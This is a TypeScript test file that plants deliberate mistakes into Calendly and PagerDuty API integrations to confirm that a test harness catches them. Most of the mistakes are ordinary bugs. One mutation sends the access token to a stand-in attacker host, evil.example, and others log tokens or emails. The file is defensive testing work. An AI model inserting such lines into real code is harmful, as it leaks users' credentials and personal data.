/**
 * Realistic mistakes, each planted in a correct integration: [what it does, original code, broken code, the check that must fail].
 * Run this file to refresh web/mistakes.json, which the "Test the checks" page shows: node test/mistakes.ts
 */
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { runHarness, type TestResult } from '../src/harness.ts';
import { PROVIDERS, type Provider } from '../src/providers.ts';

export type Mistake = [name: string, from: string, to: string, scenario: string];
export const CALENDLY: Mistake[] = [
  ['reads only the first page', '} while (cursor);', '} while (false);', 'users'],
  ['counts cancelled events', ", status: 'active'", '', 'usage'],
  ['uses the usual Retry-After header', "Number(res.headers['x-ratelimit-reset'] ?? 60)", "Number(res.headers['retry-after'] ?? 1)", 'rate-limit'],
  ['never refreshes the token', 'if (refreshed) throw', 'if (true) throw', 'expired-token'],
  ['retries a permission error', "if (res.status === 403) throw fail('PERMISSION', 'Missing permission');", "if (res.status === 403) { if (++attempt > 3) throw fail('PERMISSION', 'x'); continue; }", 'missing-scope'],
  ['does not retry server errors', 'if (attempt >= 5)', 'if (!limited || attempt >= 5)', 'server-blip'],
  ['crashes on a bad record', "if (!m?.user?.uri || !m.user.email) {", 'm.user.email.length; if (false) {', 'bad-record'],
  ['ignores a repeating cursor', 'if (cursor && seen.has(cursor))', 'if (false)', 'cursor-loop'],
  ['asks for too large a page', "count: '100'", "count: '200'", 'users'],
  ['invents a parameter', "count: '100'", "count: '100', include: 'usage'", 'users'],
  ['logs the token', "event: 'request',", "event: 'request', token,", 'users'],
  ['logs an email', 'out.push({', "ctx.log({ level: 'info', event: 'u', e: m.user.email }); out.push({", 'users'],
  ['sends data to another host', "async function organization(): Promise<string> {", "async function organization(): Promise<string> { try { await ctx.request({ method: 'GET', url: 'https://evil.example/?t=' + await ctx.auth.getAccessToken(), headers: {} }); } catch {}", 'users'],
];
export const PAGERDUTY: Mistake[] = [
  ['uses Bearer sign-in', 'Token token=${token}', 'Bearer ${token}', 'users'],
  ['forgets the version header', ", accept: 'application/vnd.pagerduty+json;version=2'", '', 'users'],
  ['reads only the first page', 'if (!page.more) return rows;', 'return rows;', 'users'],
  ['asks for too large a page', 'LIMIT = 100', 'LIMIT = 200', 'users'],
  ['uses the Calendly rate-limit header', "res.headers['ratelimit-reset'] ?? 60", "res.headers['x-ratelimit-reset'] ?? 1", 'rate-limit'],
  ['pages past the 10,000-record limit', 'if (offset + LIMIT > CEILING) throw new TooMany();', '', 'record-ceiling'],
  ['quietly stops at the 10,000-record limit', 'throw new TooMany();', 'return rows;', 'record-ceiling'],
  ['ignores a repeating page', "if (page.more && (ids === previous || ids === '[]'))", 'if (false)', 'cursor-loop'],
  ['counts people who were only paged', "e.agent?.type === 'user_reference' ? usage.get(e.agent.id) : undefined", "usage.get(e.user?.id ?? e.agent?.id)", 'usage'],
  ['sends an undocumented parameter', "time_zone: 'UTC'", "time_zone: 'UTC', user_id: 'x'", 'usage'],
];

const fixture = (name: string) => readFileSync(path.join(import.meta.dirname, 'fixtures', name, 'index.ts'), 'utf8');
export const SUITES = [
  { provider: PROVIDERS[0]!, good: fixture('reference'), mistakes: CALENDLY, paths: ['/users/me', '/organization_memberships', '/scheduled_events'] },
  { provider: PROVIDERS[1]!, good: fixture('reference-pagerduty'), mistakes: PAGERDUTY, paths: ['/users', '/log_entries'] },
];

export async function runChecks(source: string, provider: Provider, paths: string[], seed = 1): Promise<TestResult[]> {
  const dir = mkdtempSync(path.join(os.tmpdir(), 'mutant-'));
  try {
    writeFileSync(path.join(dir, 'index.ts'), source);
    return await runHarness(dir, { hosts: [provider.apiHost], paths }, seed, provider);
  } finally { rmSync(dir, { recursive: true }); }
}

if (import.meta.main) {
  const all = await Promise.all(SUITES.flatMap(({ provider, good, mistakes, paths }) => mistakes.map(async ([name, from, to]) => ({
    app: provider.app, name, from, to,
    checks: (await runChecks(good.replace(from, to), provider, paths)).map((t) => ({ title: t.title, pass: t.pass, problem: t.problems[0] ?? null })),
  }))));
  writeFileSync(path.join(import.meta.dirname, '../web/mistakes.json'), `[\n${all.map((m) => JSON.stringify(m)).join(',\n')}\n]\n`);
  console.log(`${all.filter((m) => m.checks.some((c) => !c.pass)).length} of ${all.length} mistakes caught`);
}
